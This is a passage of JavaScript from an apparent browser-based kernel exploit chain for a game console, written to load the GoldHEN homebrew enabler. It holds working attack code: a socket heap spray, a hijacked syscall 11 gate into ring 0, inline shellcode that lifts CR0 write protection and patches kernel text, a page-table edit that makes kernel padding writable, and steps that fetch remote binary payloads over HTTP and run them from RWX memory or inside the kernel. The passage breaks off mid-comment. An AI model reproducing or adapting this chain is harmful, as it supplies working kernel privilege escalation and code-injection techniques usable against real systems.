    if (batch) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      for (let i = 0; i < calls.length; i += batch) {
        prepared.push(hh.prepareMany(calls.slice(i, i + batch)));
      }
      /* warm the path: the first entry of a run paid 19 ms where the rest
         paid 4, and that difference has no business being inside the window */
      hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
    }

    const t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    sc(S.close, doomed);
    if (batch) {
      for (let i = 0; i < prepared.length; i++) hh.runPrepared(prepared[i]);
    } else {
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
    }
    const t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    this.window = t1 - t0;
    this.batched = batch;
    /* should the hole have stayed empty, a fresh clone drops a real pointer
       in, which makes the second arm() merely useless instead of fatal */
    for (let i = 0; i < TUNE.spare; i++) this.hold("/dev/apm");

    this.sprayed = socks.length;
    const r = arm();
    for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
    say("    window " + this.window.toFixed(2) + " ms for " + socks.length
        + " setsockopt in " + (this.batched ? prepared.length : socks.length) + " entries");
    return r;
  };

  return s;
}

function ran(r) { return r !== null && r === -1; }

function qAt(buf, off) {
  return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
}

/* ----------------------------------------- ring 0 through syscall 11 */

/* The bootstrap pointed sysent[11] at a planted `jmp [rsi]`. sy_call is
   entered with rdi = thread and rsi = the argument vector, so the jump lands
   on whatever address the first argument carries.

   The original issues this with the loader's native call. A host whose
   syscall primitive takes an arbitrary number could call syscall 11 straight;
   raw13's sc() goes through a per-number stub table that has no entry for 11,
   so the two byte userland stub stays and is entered with callAddr. */
const GATE = 0x0a0, BODY = 0x0c0, OUT = 0x400, FLAG = 0x420, STAGE = 0x440;
const STAGE_MAX = 0x400;
const SIGIL = 0x600D600D;

function openRing0(roomAt) {
  const r = { at: roomAt, body: codeAt(roomAt, BODY) };
  codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  r.begin = function () { return this.body.reset(); };

  /* the gate returns the thread's value, not ours, so the body raises a flag
     of its own as its very last act and that is what we test */
  r.run = function () {
    this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
    wr4(plus(this.at, FLAG), 0);
    host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
    return (rd4(plus(this.at, FLAG)) >>> 0) === (SIGIL >>> 0);
  };

  r.out = function () { return rd8(plus(this.at, OUT)); };

  r.thread = function () {
    this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
    return this.run() ? this.out() : null;
  };

  r.base = function () {
    const c = this.begin();
    c.hex("b9").dw(0xc0000082).hex("0f32");
    c.hex("48c1e220").hex("89c0").hex("4809c2");
    c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
    return this.run() ? plus(this.out(), -0x1c0) : null;
  };

  /* rep movsb inside the write protection bracket, so the same primitive
     serves kernel data and kernel text. Only writes need the bracket, and
     every clear of it is a window in which this thread must not be
     interrupted -- so reads do not open one. */
  r.copy = function (dst, src, len, guarded) {
    const c = this.begin();
    if (guarded) c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    c.hex("48bf").qw(dst);
    c.hex("48be").qw(src);
    c.hex("48b9").qw(splitNum(len));
    c.hex("fc").hex("f3a4");
    if (guarded) c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  /* All of them in one entry, with the write protection lifted once. Several
     of these sit in the hottest routines in the kernel and the other cores
     keep running them; a patch written in its own call is a window in which
     one of them can fetch a half written instruction. */
  r.apply = function (base, list) {
    const c = this.begin();
    c.hex("48b9").qw(base);
    c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      if (bytes.length === 1) c.hex("c681");
      else if (bytes.length === 2) c.hex("66c781");
      else c.hex("c781");
      c.dw(list[i][0]).imm(bytes);
    }
    c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.read = function (at, len) {
    len = len || 8;
    if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
    return rdbuf(plus(this.at, STAGE), len);
  };

  r.read_v = function (at) {
    const s = this.read(at, 8);
    if (!s) return null;
    let lo = 0, hi = 0;
    for (let i = 3; i >= 0; i--) lo = lo * 256 + s[i];
    for (let i = 7; i >= 4; i--) hi = hi * 256 + s[i];
    return v(lo, hi);
  };

  r.write = function (at, bytes) {
    wrbuf(plus(this.at, STAGE), bytes);
    return this.copy(at, plus(this.at, STAGE), bytes.length, true);
  };

  r.write_v = function (at, q) {
    const b = new Uint8Array(8);
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256); }
    for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256); }
    return this.write(at, b);
  };

  return r;
}

/* ------------------------------------------------------ the host's state */

function isZero(q) { return !q || ((q.low >>> 0) === 0 && (q.hi >>> 0) === 0); }

/* dynlib_get_info fills in the name here and nothing else -- no segment
   array, so no base -- and the mappings carry no path either. So identity
   comes from content: fifteen byte patterns at fixed offsets inside this
   module, which is a stronger fingerprint than a name would be. The map
   supplies the bounds, so every read lands inside a mapping that exists,
   and only mappings long enough to hold the whole span are touched.

   The listing is kept afterwards. The kernel walks its vm_map entries in
   address order and so does this one, so an index here is the same index
   there -- and the chain that walks the kernel side has to be told how far
   to go. Four times further than necessary is four times the ring 0 work
   on a hijacked stack. */
let MAPS = null;

function findLibByShape() {
  const r = { base: null, entries: 0, big: 0, first: [], note: null };
  MAPS = [];
  const pid = sc(S.getpid).i32;
  const mib = alloc(16);
  mib.dv.setInt32(0, 1, true); mib.dv.setInt32(4, 14, true);
  mib.dv.setInt32(8, 32, true); mib.dv.setInt32(12, pid, true);
  const len = alloc(8);
  len.dv.setUint32(0, 0, true); len.dv.setUint32(4, 0, true);
  let rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
  let need = len.dv.getUint32(0, true);
  if (rv !== 0 || !need) { r.note = "vmmap sizing rv=" + rv; return r; }
  const buf = alloc(need + 0x8000);
  len.dv.setUint32(0, need + 0x8000, true); len.dv.setUint32(4, 0, true);
  rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
  if (rv !== 0 || !used) { r.note = "vmmap read rv=" + rv; return r; }

  const span = HOST.last;                     /* everything we ever touch */
  const cand = [];
  let off = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    r.entries++;
    const start = qAt(buf, off + 8), stop = qAt(buf, off + 16);
    MAPS.push([start, stop]);
    if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
    const bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
    if (start.hi > 0 && (start.low & 0x3fff) === 0 && bytes >= span) {
      cand.push(start); r.big++;
    }
    off += size;
  }

  /* two patterns, far apart, is already beyond coincidence */
  const probes = [GADGETS.pivot, GADGETS.memcpy];
  for (let i = 0; i < cand.length; i++) {
    let all = true;
    for (let k = 0; k < probes.length && all; k++) {
      const want = unhex(probes[k][1]);
      if (!sameBytes(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
    }
    if (all) { r.base = cand[i]; return r; }
  }
  r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
  return r;
}

/* Reports instead of returning a bare value: when this comes back empty the
   caller has to know whether the listing failed, the module was absent, or it
   was there with a zero base -- those need different answers, and a zero
   int64 is truthy, which is how a zero base once reached a read as a bare
   gadget offset. */
function findLib(name) {
  const r = { base: null, rv: null, count: 0, seen: [], note: null };
  const list = alloc(4 * 0x300), count = alloc(8);
  count.dv.setUint32(0, 0, true); count.dv.setUint32(4, 0, true);
  r.rv = sc(S.dynlib_get_list, list.at, 0x300, count.at).i32;
  r.count = count.dv.getUint32(0, true);
  if (r.rv !== 0) { r.note = "dynlib_get_list rv=" + r.rv; return r; }
  if (!r.count) { r.note = "the module list came back empty"; return r; }

  const info = alloc(0x160);
  for (let i = 0; i < r.count; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
    if (rv !== 0) continue;
    let nm = "";
    for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
    if (r.seen.length < 6) r.seen.push(nm);
    if (nm === name) {
      let b = qAt(info, 0x108);
      if (!isZero(b)) { r.base = b; r.at = "0x108"; return r; }
      /* The segment array does not sit where it does in a game process. Let
         the struct say where it is instead of guessing: a module base is a
         userland address on the 16 KiB grid, and there are very few of those
         in 0x160 bytes. */
      const cand = [];
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const q = qAt(info, o);
        if (isZero(q)) continue;
        if (q.hi > 0x40) continue;
        if ((q.low & 0x3fff) !== 0) continue;
        cand.push("+0x" + o.toString(16) + "=" + text(q));
        if (r.base === null) { r.base = q; r.at = "+0x" + o.toString(16); }
      }
      r.note = cand.length
        ? ("base not at +0x108; grid aligned candidates: " + cand.join(" "))
        : "found " + name + " but no plausible base anywhere in the info struct";
      return r;
    }
  }
  r.note = name + " is not among the " + r.count + " modules";
  return r;
}

/* Which core we may run on is not ours to choose: this process is confined
   to a subset, and in a browser that subset does not contain core 0. Setting
   bit 0 regardless fails, the thread stays free to migrate, and then the free
   and the refill land in different per cpu buckets -- the hole is filled by
   somebody else and the pivot takes its stack pointer from a stranger. So ask
   first, then pin to the lowest core actually allowed. */
function pinCore() {
  const mask = alloc(16);
  mask.u8.fill(0);
  let rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
  if (rv !== 0) return { ok: false, note: "getaffinity rv=" + rv };

  let core = -1, allowed = [];
  for (let b = 0; b < 128; b++) {
    if ((mask.u8[b >> 3] >> (b & 7)) & 1) { if (core < 0) core = b; allowed.push(b); }
  }
  if (core < 0) return { ok: false, note: "no core in the mask" };

  mask.u8.fill(0);
  mask.u8[core >> 3] = 1 << (core & 7);
  rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
  return { ok: rv === 0, core: core, allowed: allowed.join(","), note: "setaffinity rv=" + rv };
}

/* ------------------------------------------------------- the payload */

/* Fetch a file once. Both loaders are handed the bytes, so deciding the
   format does not cost a second request. */
async function fetchBytes(url, tag) {
  try {
    const r = await fetch(url);
    if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
    return new Uint8Array(await r.arrayBuffer());
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  }
}

/* The kernel patch set. It belongs to GOLDHEN, not to the composite
   image: the blob writes 57 kernel text sites, of which afterglow covers 25 --
   fifteen from PATCHES and ten more from BOOTSTRAP. The remaining 32 are
   exactly what GoldHEN's own code expects to find: a block of 29 from
   0x125791 to 0x125871, plus 0x2fcb5c, 0x391fc6 and 0x3be3c0.

   It runs for both image forms. A raw payload that started without it brought
   GoldHEN up (FTP answered) but left it running without its patches. */
async function runPatchSet(room) {
  const c = host();
  /* 14.02 carries no patch set, and does not need one. The blob writes 57
     fixed kernel addresses -- 14.00's. On 14.02 those are other functions, so
     it would patch the wrong code rather than fail loudly. The 14.02 enabler
     is self-contained: it applies its own sixteen kernel patches at its own
     RVAs, which is why the raw payload path loads it directly. */
  if (FW_KEY === "14.02" || FW_KEY === "14.04") {
    say("[p] patchset skipped -- the " + FW_KEY + " enabler patches the kernel itself");
    return true;
  }
  let pset = null;
  try {
    /* One set per firmware. The blob writes fixed kernel addresses -- 57 of
       them on 14.00 -- so the wrong one does not merely fail, it writes into
       a kernel that has those addresses somewhere else. */
    const r2 = await fetch("patchset-" + FW_KEY.replace(".", "") + ".bin");
    if (r2.ok) pset = new Uint8Array(await r2.arrayBuffer());
  } catch (e) {}
  if (!pset || !pset.length) {
    say("[g] no patch set for firmware " + FW_KEY
        + " -- GoldHEN will not be started without it");
    return false;
  }
  if (pset.length > 0x400 - 0xc0) {
    say("[g] the patch set does not fit in the body area");
    return false;
  }
  wrbuf(plus(room, 0xc0), pset);
  const pr = c.callAddr(plus(room, GATE), [11, plus(room, 0xc0)]);
  say("[g] [0] kernel patch set, " + pset.length + " bytes from the libc tail -> 0x"
      + ((pr && pr.lo >>> 0) || 0).toString(16));
  return true;
}

/* Which loader runs is decided by the CONTENT, not by the file name. There
   are two forms and they look alike from outside:
     - composite image: stub area plus payload at 0x50000, exactly
       nlOff+nlLen bytes. Needs the patch chain, the trampoline and the
       padding RW.
     - raw payload: begins with `e9` (jmp rel32), like hen.bin. Mapped and
       started as a thread.
   A GoldHEN build of 297,496 bytes is the second form; going by its name it
   would have taken the composite path and been rejected by the length
   check. */
async function loadEnabler(url, k, kbase, room) {
  const blob = await fetchBytes(url, "e");
  if (blob === null) return false;
  if (blob.length === GH.nlOff + GH.nlLen) {
    say("[e] " + blob.length + " bytes -- composite image, patch chain path");
    return loadGoldhen(url, k, kbase, room, blob);
  }
  if (blob.length && blob[0] === 0xe9) {
    say("[e] " + blob.length + " bytes, leading jmp -- raw payload path");
    // Here too: GoldHEN expects to find its patches in place.
    if (!(await runPatchSet(room))) return false;
    return loadPayload(url, blob);
  }
  say("[e] " + blob.length + " bytes: neither the composite image ("
      + (GH.nlOff + GH.nlLen) + ") nor a raw payload (leading jmp) -- refusing");
  return false;
}

/* A homebrew enabler is a raw blob that starts with a jmp, not an ELF. It
   goes into a page that is executable only because the kernel patch opened
   rwx, and it runs on its own thread so this one stays free. pthread_create
   is taken out of WebKit's import table and checked against libkernel before
   it is called -- a wrong pointer here runs the payload nowhere.

   Must come after the handles are defused: the enabler can restart SceShellUI,
   and if this process is torn down with the handles still live, that is the
   hang. */
async function loadPayload(url, preloaded) {
  const c = host();
  let blob = preloaded || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }

  if (!blob.length) { say("[p] " + url + " is empty"); return false; }
  if (blob[0] !== 0xe9) {
    say("[p] " + url + " does not start with a jmp -- not a raw payload, refusing");
    return false;
  }

  const size = (blob.length + 0x3fff) & ~0x3fff;
  const m = sc(S.mmap, 0, size, 7, 0x1002, -1, 0);
  const entry = v(m.lo, m.hi);
  if (m.i32 === -1 || (entry.hi >>> 0) === 0) {
    say("[p] mmap rwx failed, errno " + c.errno()); return false;
  }

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(entry, o), v(lo >>> 0, hi >>> 0));
  }
  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    const q = c.p.read8(plus(entry, o));
    if ((q.low >>> 0) !== (lo >>> 0) || (q.hi >>> 0) !== (hi >>> 0)) {
      say("[p] copy mismatch at 0x" + o.toString(16)); return false;
    }
  }

  /* The table blanks both pthread_create fields for 14.00, but only one of
     them deserved it: the import slot is an offset into WebKit, and 14.00
     ships the same WebKit build as 13.52, so that slot did not move.
     k_pthread_create is a libkernel offset and libkernel did move. The
     second was only ever used to check the first, so check it against
     libkernel's own bounds instead -- a slot that resolves into libkernel
     is the right slot, whatever the table says. */
  const SLOT_SHARED_WK = 0x3cb9c00;
  const slot = (c.off && c.off.wk___imp_pthread_create !== undefined)
    ? c.off.wk___imp_pthread_create : SLOT_SHARED_WK;
  if (!c.webkitBase || !c.libkernelBase) {
    say("[p] no module bases -- payload sits loaded at " + text(entry) + ", not started");
    return false;
  }
  const fnr = c.p.read8(c.webkitBase.add32(slot));
  const fn = v(fnr.low, fnr.hi);
  const d = (fn.hi - (c.libkernelBase.hi >>> 0)) * LOW + (fn.low - (c.libkernelBase.low >>> 0));
  if ((fn.hi >>> 0) !== (c.libkernelBase.hi >>> 0) || d <= 0 || d > 0x400000) {
    say("[p] slot +0x" + slot.toString(16) + " holds " + text(fn)
        + ", not inside libkernel " + text(c.libkernelBase) + " -- not calling it");
    return false;
  }
  say("[p] pthread_create at " + text(fn) + " = libkernel +0x" + d.toString(16));

  const thr = alloc(8);
  thr.u8.fill(0);
  const rc = c.callAddr(fn, [thr.at, 0, entry, 0]).i32;
  const handle = qAt(thr, 0);
  const started = rc === 0 && (handle.hi >>> 0) > 0;
  say("[p] " + blob.length + " bytes at " + text(entry) + ", thread rc=" + rc
      + (started ? " -- running" : " -- did NOT start"));
  return started;
}

/* ------------------------------------------------------- GoldHEN */

/* This image is not a payload in the sense hen.bin is. The first 0x50000
   bytes are a stub area -- a gate at 0x47c00, a trampoline at 0x47c40, a
   marker pair at 0x47e80 -- and the GoldHEN payload proper sits at 0x50000
   and is 636760 bytes, which together is exactly the file's length. The
   payload is not run in userland at all: it is copied into the kernel's text
   padding and main's chain is then driven one call at a time through
   syscall 11, so that a call which does not come back can be named instead
   of guessed. The step order is the Lua implementation's.

   The buffer must be a fresh mmap, not an allocator's: a calloc buffer is
   not executable throughout -- measured, one page in eighteen -- and a ring 0
   jump into a page without the bit is a panic without a signal. A fresh
   mapping is executable throughout once the kernel patch is in. */
const GH = {
  tor: 0x47c00, tram: 0x47c40, mark: 0x47e80, kptr: 0x47b20,
  nlOff: 0x50000, nlLen: 636760,
  rvaPad: 0xb3c000, rvaKmem: 0x466540,
};

const GH_STEPS = [
  [0x12f35, "detect firmware, fill the pointer table"],
  [0x9ba88, "UI notice 'GoldHEN'", { ptr: true, rdi: 0x99eeb, esi: 0x1f4 }],
  [0x5cc6,  "save the original pointer from [0x9b8c0]"],
  [0x945,   "kernel patches A"],
  [0xf92,   "kernel patches B"],
  [0x2a4d,  "testkit fake, kernel patches, ShellCore/ShellUI patches"],
  [0x244e,  "syscalls 11/0xc5/0xc6 -- the door runs through GoldHEN from here"],
  [0x3306,  "0x2695 (54 kernel patches) + SceRemotePlay + exec handler"],
  [0x12f53, "notice 'GoldHEN v2.4b18.12 loaded!'", { rdi: 0x99ef3, esi: 0 }],
  [0x32c4,  "inject klog      -> 3232"],
  [0x325a,  "inject FTP       -> 2121"],
  [0x328f,  "inject BinLoader -> 9090"],
  [0x31af,  "inject mono ELF  -> SceShellUI"],
  [0x1dd,   "last hook on sysent[591]; turns write protection back on"],
  [0x9bad0, "klog line '[GoldHEN] All done!'", { ptr: true, rdi: 0x99f1e }],
];

/* The payload's BSS lives in the kernel's RX text padding, and it writes
   into it 83 times without bracketing. During main's chain those writes get
   through because every step is wrapped in wp_off/wp_on; GoldHEN's later
   syscall hooks run with CR0.WP=1 and fall over -- a delayed death, far
   enough from its cause to be misread. One RW bit in the page directory
   entry that covers the padding fixes it. It does not survive a reboot.

   The Lua version drives every read through GoldHEN's own trampoline because
   that is its only way into ring 0. We already hold afterglow's gate, so this
   is plain reads and one write.

   Three cross-checks before anything is written: a guessed read of a kernel
   address is a cold start. */
const PT = {
  g1: 0x1b2c394, g2: 0x1b2c398, kphys: 0x1b2c420, pmpml4: 0x1b2c3c0,
  padFrom: 0xb3c000, padTo: 0xbe35d8,
};

function paddingRW(k, kbase) {
  const rd = function (a2) { return k.read_v(a2); };
  const kat = function (rva) { return plus(kbase, rva); };

  const g1 = rd(kat(PT.g1)), g2 = rd(kat(PT.g2));
  if (!g1 || !g2) { say("[rw] the dmap dwords are not readable"); return false; }
  /* DMAP = 0xffff800000000000 | (g1 << 39) | (g2 << 30) */
  const a1 = g1.low >>> 0, a2v = g2.low >>> 0;
  const dmap = v(((a2v & 3) * 0x40000000) >>> 0,
                 (0xffff8000 | ((a1 << 7) >>> 0) | (a2v >>> 2)) >>> 0);

  const kph = rd(kat(PT.kphys));
  if (!kph) { say("[rw] KPML4phys not readable"); return false; }
  /* the page directory root, as a kernel address through the direct map */
  const p4 = v((dmap.low + kph.low) >>> 0,
               (dmap.hi + kph.hi + (((dmap.low >>> 0) + (kph.low >>> 0) > 0xffffffff) ? 1 : 0)) >>> 0);

  const pm = rd(kat(PT.pmpml4));
  if (!pm || !same(pm, p4)) {
    say("[rw] kernel_pmap->pm_pml4 is " + (pm ? text(pm) : "unreadable")
        + ", the calculation says " + text(p4) + " -- nothing written");
    return false;
  }
  say("[rw] dmap " + text(dmap) + ", pml4 " + text(p4) + " confirmed against kernel_pmap");

  /* one entry per level, by index out of the virtual address */
  const target = kat(PT.padFrom);
  const i4 = (target.hi >>> 7) & 511;
  const i3 = (((target.low >>> 30) & 3) | ((target.hi & 127) << 2)) & 511;
  const i2 = (target.low >>> 21) & 511;

  const viaDmap = function (ent) {               /* entry -> next table, mapped */
    const pl = (ent.low & 0xfffff000) >>> 0, ph = (ent.hi & 0x000fffff) >>> 0;
    return v((dmap.low + pl) >>> 0,
             (dmap.hi + ph + (((dmap.low >>> 0) + pl > 0xffffffff) ? 1 : 0)) >>> 0);
  };

  const e4 = rd(plus(p4, i4 * 8));
  if (!e4 || (e4.low & 1) === 0) { say("[rw] pml4 entry " + i4 + " not present"); return false; }
  const e3at = plus(viaDmap(e4), i3 * 8);
  const e3 = rd(e3at);
  if (!e3 || (e3.low & 1) === 0) { say("[rw] pdp entry " + i3 + " not present"); return false; }
  if ((e3.low & 0x80) !== 0) { say("[rw] the pdp entry is a 1 GiB page -- not handled"); return false; }
  const e2at = plus(viaDmap(e3), i2 * 8);
  const e2 = rd(e2at);
  if (!e2 || (e2.low & 1) === 0) { say("[rw] pd entry " + i2 + " not present"); return false; }

  const big = (e2.low & 0x80) !== 0;
  if (!big) { say("[rw] the pd entry is not a large page -- the padding is split, not handled"); return false; }
  /* both ends of the padding have to sit inside this one 2 MiB page */
  if (((PT.padFrom >>> 21) !== (PT.padTo >>> 21))) {
    say("[rw] the padding crosses a 2 MiB boundary -- one entry is not enough");
    return false;
  }
  if ((e2.low & 2) !== 0) { say("[rw] the padding already carries RW"); return true; }

  if (!k.write_v(e2at, v((e2.low | 2) >>> 0, e2.hi))) {
    say("[rw] the page directory entry is not writable"); return false;
  }
  const back = rd(e2at);
  if (!back || (back.low & 2) === 0) { say("[rw] the RW bit did not stick"); return false; }
  say("[rw] RW set on the pd entry at " + text(e2at) + " -- the padding is writable");
  return true;
}

async function loadGoldhen(url, k, kbase, room, preloaded) {
  const c = host();
  let blob = preloaded || null;
  if (blob === null) {
    blob = await fetchBytes(url, "g");
    if (blob === null) return false;
  }

  if (blob.length !== GH.nlOff + GH.nlLen) {
    say("[g] " + blob.length + " bytes, expected " + (GH.nlOff + GH.nlLen)
        + " -- this is not the image this recipe describes");
    return false;
  }

  const size = (blob.length + 0x4fff) & ~0xfff;
  const m = sc(S.mmap, 0, size + 0x1000, 3, 0x1002, -1, 0);
  const buf = v(m.lo, m.hi);
  if (m.i32 === -1 || (buf.hi >>> 0) === 0) { say("[g] mmap failed, errno " + c.errno()); return false; }
  /* touch every page: the kernel writes in here, and a lazily mapped page
     would fault in ring 0 */
  for (let o = 0; o <= size; o += 0x1000) wr4(plus(buf, o), 0);
  if (sc(S.mprotect, buf, size + 0x1000, 7).i32 !== 0) {
    say("[g] mprotect rwx failed, errno " + c.errno()); return false;
  }
  /* Only the trampoline page is ever entered from this mapping. Executability
     here is per page, and that is measured, not assumed: page 0x47000 carries
     ring 0 code, page 0 does not -- a three byte probe there took the console
     down. So the gate stub and the trampoline live at 0x47c00/0x47c40
     and nothing else from this image is ever jumped to. */
  codeAt(buf, GH.tor).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  /* Before ring 0 is sent in there, ask from ring 3. Touching a page with a
     write gives it RW and no X; an instruction fetch needs another fault to
     add it, and that fault taken in ring 0 on a userland page is the
     documented death. A plain `ret` entered with callAddr runs in ring 3
     instead: if the page carries no X the WebProcess dies and the console
     does not. Same question, a page instead of a console. */
  codeAt(buf, GH.tram + 0x200).hex("c3");
  const r3 = c.callAddr(plus(buf, GH.tram + 0x200), []);
  if (r3 === undefined || r3 === null) {
    say("[g] the trampoline page does not execute even in ring 3 -- stopping");
    return false;
  }
  say("[g] trampoline page executes in ring 3, so ring 0 may follow");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(buf, o), v(lo >>> 0, hi >>> 0));
  }
  say("[g] " + blob.length + " bytes at " + text(buf));

  /* the userland side of the gate, exactly as the ring 0 work uses it */
  const gate = codeAt(buf, GH.tor);
  gate.hex("4831c0").hex("4989ca").hex("0f05").hex("c3");


  let t = null;
  const tram = { n: 0 };
  const b1 = function (x) { wr1(plus(buf, GH.tram + tram.n), x); tram.n++; };
  const hex = function (h) { const u = unhex(h); for (let i = 0; i < u.length; i++) b1(u[i]); };
  const i32 = function (n) { for (let k = 0; k < 4; k++) b1(Math.floor(n / Math.pow(256, k)) % 256); };
  const q64 = function (q) { i32(q.low >>> 0); i32(q.hi >>> 0); };
  const callAbs = function (rva) { hex("48b8"); q64(plus(t, rva)); hex("ffd0"); };
  const wpOff = function () { hex("0f20c0"); hex("4825"); i32(0xfffeffff); hex("0f22c0"); };
  const wpOn  = function () { hex("0f20c0"); hex("480d"); i32(0x00010000); hex("0f22c0"); };
  const fire  = function () {
    const r = c.callAddr(plus(buf, GH.tor), [11, plus(buf, GH.tram)]);
    return r.lo >>> 0;
  };
  const markClear = function (s2) {
    wr4(plus(buf, GH.mark + s2 * 8), 0xDEADBEEF);
    wr4(plus(buf, GH.mark + s2 * 8 + 4), 0xDEADBEEF);
  };
  const markRead = function (s2) {
    return [rd4(plus(buf, GH.mark + s2 * 8)), rd4(plus(buf, GH.mark + s2 * 8 + 4))];
  };

  /* GoldHEN's own patch set, which is not afterglow's -- runPatchSet above
     says what the difference is. The blob is position independent, takes no
     arguments, fetches the kernel base through rdmsr and ends in ret, so it
     only has to sit somewhere ring 0 may run from.

     Not in this mapping. It goes in the libc text tail at rva 0x130730 --
     the same room afterglow runs its own ring 0 bodies from, and the only
     region here proven executable in ring 0 by every call made so far. The
     three byte test above proved the page at +0x47000 and nothing about any
     other; executability is per page, measured at one page in eighteen. The
     set fits in the body area, +0xc0 to +0x400, and afterglow rebuilds that
     body on its next use. */
  if (!(await runPatchSet(room))) return false;

  /* The Lua chain calls 0x144d and 0xce9 here. Their job is to work out the
     kernel base and leave it at +0x47b20, which step 4 then reads back -- we
     have had that base since [1] and it was checked against the gate at [7],
     so the two calls buy nothing.

     Skipping them is also what keeps this safe. They sit at image offset
     0x144d, on the mapping's second page; the trampoline sits at 0x47c40, on
     a page every call so far has already run from. Executability here is per
     page -- measured at one page in eighteen on an allocator buffer -- and
     the three byte test proves only the page it ran on. With
     these two gone, the only code entered from this mapping is the
     trampoline, and everything else runs from the kernel's own padding. */
  const kb = kbase;
  t = plus(kb, GH.rvaPad);
  wr8(plus(buf, GH.kptr), plus(kb, GH.rvaKmem));
  say("[g] kernel base " + text(kb) + " (from the exploit), padding " + text(t));

  /* before a single byte of GoldHEN goes into the padding */
  if (!paddingRW(k, kb)) { say("[g] stopping: the padding would stay read only"); return false; }

  /* the payload goes into the kernel's padding, not into a thread */
  tram.n = 0;
  wpOff();
  hex("48be"); q64(plus(buf, GH.nlOff));
  hex("48bf"); q64(t);
  hex("b9"); i32(GH.nlLen);
  hex("fc"); hex("f3a4");
  wpOn();
  hex("b8"); i32(0x5758); hex("c3");
  const cp = fire();
  if (cp !== 0x5758) { say("[g] copy into the padding returned 0x" + cp.toString(16)); return false; }
  say("[g] [3] " + GH.nlLen + " bytes into the padding");

  let good = 0, silent = 0;
  for (let n = 0; n < GH_STEPS.length; n++) {
    const rva = GH_STEPS[n][0], what = GH_STEPS[n][1], o = GH_STEPS[n][2] || {};
    markClear(0);
    tram.n = 0;
    wpOff();
    if (o.rdi !== undefined) { hex("48bf"); q64(plus(t, o.rdi)); }
    if (o.esi !== undefined) { hex("be"); i32(o.esi); }
    hex("31c0");
    if (o.ptr) { hex("48b8"); q64(plus(t, rva)); hex("488b00"); hex("ffd0"); }
    else callAbs(rva);
    hex("4898");
    hex("48b9"); q64(plus(buf, GH.mark));
    hex("488901");
    wpOn(); hex("31c0"); hex("c3");
    fire();
    const mk = markRead(0);
    if (mk[1] === 0xDEADBEEF) {
      say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " did NOT come back -- " + what);
      silent++;
    } else {
      let rc = mk[0];
      if (mk[1] === 0xffffffff) rc = mk[0] - 0x100000000;
      good++;
      if (rc !== 0) say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " rc=" + rc
                        + (rc === 3 ? " (target already injected)" : ""));
    }
  }
  say("[g] " + good + " of " + GH_STEPS.length + " calls returned, " + silent + " silent");
  return silent === 0;
}

/* ------------------------------------------------- defusing the handles */

/* Every attempt leaves device handles and a queue behind. Closing them during
   the run kills the console; leaving them kills it when the process dies,
   because neither teardown finishes -- the device close ends in
   destroy_dev_sched, and closing a queue walks its notes and detaches each
   one from a device that is gone.

   So neither path is taken. Both operation tables are copied into the zero
   filled tail of kernel text, the close entry of each copy is pointed at an
